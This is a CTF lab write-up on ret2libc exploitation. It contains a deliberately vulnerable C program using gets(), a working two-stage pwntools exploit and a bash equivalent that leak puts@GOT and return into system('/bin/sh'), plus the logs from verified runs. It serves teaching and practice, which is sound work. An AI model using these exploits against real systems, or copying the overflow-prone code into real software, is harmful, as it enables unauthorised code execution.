# ret2libc (leak libc, return to system)

> **Category:** PWN · ROP · **Difficulty:** Intermediate · **Owner:** P3 · **Lab demo:** `solves/s05_ret2libc.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [ROP chains (ret2syscall)](../rop-chains/README.md) · [ret2win (stack overflow to a win function)](../ret2win/README.md) · [Format string vulnerabilities](../format-string/README.md)
> **Practice first:** exercise P05 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** NX blocks shellcode and there is no win(): reuse libc instead. Leak a libc address, compute libc's base, return into `system("/bin/sh")`.
- **Objective:** Get a shell (then `cat flag.txt`).
- **Concepts:** ASLR, PLT/GOT, libc offsets, two-stage exploit.
- **Typical difficulty:** Intermediate.

## Recognition

- Overflow + NX on + no win function + dynamically linked.
- A `libc.so.6` is provided (version matters).
- `puts`/`printf` imported: useful for leaking.

## Prerequisites

- `puts@plt` prints a string from an address; `puts@got` holds puts' real libc address after the first call.
- libc base = leaked address − offset of that function in the **same** libc.
- Calling functions that use SSE (printf, system) needs a 16-byte aligned stack: add one `ret` gadget before the target if it crashes inside `movaps`.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools | Talk to the process/server, pack addresses, find gadgets | `from pwn import *; p64(addr); process('./chall')` |
| ROPgadget / ropper | List gadgets | `ROPgadget --binary ./chall \| grep 'pop rdi'` |
| libc database (libc.rip / libc-database) | Identify libc from leaked addresses | search `puts` + last 3 hex digits |
| patchelf / pwninit | Run locally with the provided libc | `pwninit` in the challenge folder |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique) (`--libc libc.so.6` prints offsets)
- `challenges/pwn/scripts/find_offset.py ./chall` (static) or `--cyclic` (crash + core file)
- `challenges/pwn/scripts/exploit_template.py ./chall > exploit.py` (local / GDB / REMOTE skeleton)

## Solving workflow

1. Offset to the return address.
2. Stage 1: `pop rdi; ret` → `puts@got` → `puts@plt` → `main` (prints the address, restarts the program).
3. Parse 6 bytes, `u64(leak.ljust(8, b'\0'))`; base = leak − libc.sym.puts (base ends in `000`).
4. Stage 2: `ret` (alignment) → `pop rdi; ret` → address of `/bin/sh` in libc → `system`.
5. Send `cat flag.txt`.

**If that fails:**
- No `pop rdi; ret` in the binary (modern gcc): ret2csu on older binaries, gadgets in libc after a leak via other means, or a format-string leak.
- One-gadget (`one_gadget libc.so.6`) instead of system when constraints fit.
- Unknown libc: leak two functions and query libc.rip.

## Worked example (verified in the local lab)

`gets()` into a 32-byte buffer, NX on, no win(). The binary ships a `pop rdi; ret` helper (modern gcc no longer emits one by default).

Challenge files (`public/05/`): `05_ret2libc.c`, `chall`, `common.h`, `core`, `flag.txt`

<!-- BEGIN lab-source src/05_ret2libc.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/05_ret2libc.c`_

```c
#include "common.h"
/* NX on, no win(): leak a libc address, then return into system("/bin/sh").
   gcc >= 12 no longer emits __libc_csu_init, so (like many CTF binaries) we ship a `pop rdi; ret` helper. */
void helper(void) { __asm__("pop %rdi; ret"); }
void vuln(void) {
    char buf[32];
    puts("Tell me a story:");
    gets(buf);
}

int main(void) { setup(); vuln(); puts("The end."); return 0; }
```
<!-- END lab-source src/05_ret2libc.c -->

<!-- BEGIN demo-code s05 -->
_File: `challenges/pwn/scripts/lab/solves/s05_ret2libc.py`_

```python
"""05 ret2libc: stage 1 leaks puts@GOT with puts() and returns to main; stage 2 calls system("/bin/sh")."""
from common import start, chall, step, show, done, find_flag, buffer_offset, protections
from pwn import ELF, ROP, p64, u64

elf, path, _ = chall("05")
show("protections", protections(elf))
off = buffer_offset(path)
libc = ELF(elf.libc.path, checksec=False)      # the libc this binary loads (here: the local system libc)
show("libc", elf.libc.path)
rop = ROP(elf)
pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
ret = rop.find_gadget(["ret"])[0]
show("pop rdi; ret", hex(pop_rdi))
step("Stage 1: puts(puts@GOT) then return to main")
_, io = start("05")
stage1 = b"A" * off + p64(pop_rdi) + p64(elf.got["puts"]) + p64(elf.plt["puts"]) + p64(elf.symbols["main"])
io.sendlineafter(b"story:\n", stage1)
leak = u64(io.recvline().strip().ljust(8, b"\x00"))
show("leaked puts address", hex(leak))
libc.address = leak - libc.symbols["puts"]
show("libc base", hex(libc.address))
step("Stage 2: system('/bin/sh') with gadgets from libc")
lrop = ROP(libc)
lpop_rdi = lrop.find_gadget(["pop rdi", "ret"])[0]
binsh = next(libc.search(b"/bin/sh\x00"))
stage2 = b"A" * off + p64(ret) + p64(lpop_rdi) + p64(binsh) + p64(libc.symbols["system"])
io.sendlineafter(b"story:\n", stage2)
io.sendline(b"cat flag.txt; exit")
out = io.recvall(timeout=3)
show("shell output", out)
done(find_flag(out))
```
<!-- END demo-code s05 -->

Output of the verified run:

<!-- BEGIN demo-output s05 -->
```text
$ python3 solves/s05_ret2libc.py
protections: arch=amd64 RELRO=Partial canary=False NX=True PIE=False
    disassembly: 4011e5:	lea    rax,[rbp-0x20]  ->  buffer at rbp-0x20
    libc: /usr/lib/x86_64-linux-gnu/libc.so.6
    pop rdi; ret: 0x4011c5
[*] Stage 1: puts(puts@GOT) then return to main
    leaked puts address: 0x7fae142879d0
    libc base: 0x7fae14200000
[*] Stage 2: system('/bin/sh') with gadgets from libc
    shell output: b'FLAG{leak_then_return_to_libc}\n'
[+] FLAG: FLAG{leak_then_return_to_libc}
```
<!-- END demo-output s05 -->

**Why it works:** stage 1 makes the program print the real address of `puts`; since offsets inside libc are fixed, that reveals where `system` and `"/bin/sh"` are. Stage 2 returns into `system("/bin/sh")` in the same process.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s05 -->
_File: `challenges/pwn/scripts/lab/solves/s05_ret2libc.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 05 ret2libc from a Kali terminal: offsets from nm/strings/ROPgadget, a bash coprocess for the two stages.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/05
libc=$(ldd ./chall | awk '/libc.so/{print $3}')
off=$(( $(objdump -d -M intel ./chall | awk '/<vuln>:/,/^$/' | grep -o 'rbp-0x[0-9a-f]*' | head -1 | cut -d- -f2) + 8 ))
pop_rdi=$(ROPgadget --binary ./chall --only "pop|ret" | awk '/: pop rdi ; ret$/ && !f {print $1; f=1}')
ret=$(ROPgadget --binary ./chall --only ret | awk '/: ret$/ && !f {print $1; f=1}')
puts_plt=0x$(objdump -d ./chall | awk '/<puts@plt>:/{print $1}')
puts_got=0x$(objdump -R ./chall | awk '/puts/{print $1}')
main=0x$(nm ./chall | awk '$3=="main"{print $1}')
puts_off=0x$(nm -D "$libc" | awk '$3 ~ /^puts@@/{print $1}')
system_off=0x$(nm -D "$libc" | awk '$3 ~ /^system@@/{print $1}')
binsh_off=0x$(strings -a -t x "$libc" | awk '/\/bin\/sh$/{print $1}')
lpop_off=$(ROPgadget --binary "$libc" --only "pop|ret" | awk '/: pop rdi ; ret$/ && !f {print $1; f=1}')
echo "[*] offset $off | pop rdi $pop_rdi | puts@plt $puts_plt | puts@got $puts_got | main $main"
echo "[*] libc $libc: puts $puts_off system $system_off /bin/sh $binsh_off pop rdi $lpop_off"
pack() { python3 -c "import sys,struct; sys.stdout.buffer.write(b'A'*$off + b''.join(struct.pack('<Q', int(x, 0)) for x in sys.argv[1:]) + b'\n')" "$@"; }
coproc P { ./chall; }
exec {IN}<&"${P[0]}" {OUT}>&"${P[1]}"        # keep the pipes even after the process exits
read -t 5 -r _ <&$IN                                           # "Tell me a story:"
pack "$pop_rdi" "$puts_got" "$puts_plt" "$main" >&$OUT
leak=$(timeout 5 head -c 6 <&$IN | xxd -p | fold -w2 | tac | tr -d '\n'); read -t 5 -r _ <&$IN
base=$(( 0x$leak - puts_off ))
printf '[*] leaked puts 0x%s -> libc base 0x%x\n' "$leak" "$base"
read -t 5 -r _ <&$IN                                           # main runs again
pack "$ret" "$(( base + lpop_off ))" "$(( base + binsh_off ))" "$(( base + system_off ))" >&$OUT
echo 'cat flag.txt; exit' >&$OUT
timeout 3 cat <&$IN | tee /tmp/o05 || true
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o05 | head -1)"
```
<!-- END demo-kali s05 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s05 -->
```text
$ bash solves/s05_ret2libc.sh
[*] offset 40 | pop rdi 0x00000000004011c5 | puts@plt 0x0000000000401060 | puts@got 0x0000000000404000 | main 0x00000000004011f9
[*] libc /lib/x86_64-linux-gnu/libc.so.6: puts 0x00000000000879d0 system 0x0000000000058750 /bin/sh 0x1cb42f pop rdi 0x00000000000993d5
[*] leaked puts 0x7f4b5b8879d0 -> libc base 0x7f4b5b800000
FLAG{leak_then_return_to_libc}
[+] FLAG: FLAG{leak_then_return_to_libc}

[stderr]
s05_ret2libc.sh: line 19:  5304 Segmentation fault      ./chall
```
<!-- END demo-kali-output s05 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Using a different libc than the server's: offsets wrong (base not ending in 000).
- Forgetting to return to `main` after the leak (the process exits and ASLR changes).
- Not stripping the newline before `u64`.

### Advanced techniques and variations

- ret2dlresolve when there is no output function.
- Leaking via `printf` or `write` with 3 arguments (needs rsi/rdx gadgets).
- Full RELRO + PIE: leak the binary base first.

## Quick reference

| Clue / situation | First action |
|---|---|
| NX + overflow + no win + dynamic | Leak puts@got, ret2libc |
| Base doesn't end in 000 | Wrong libc |
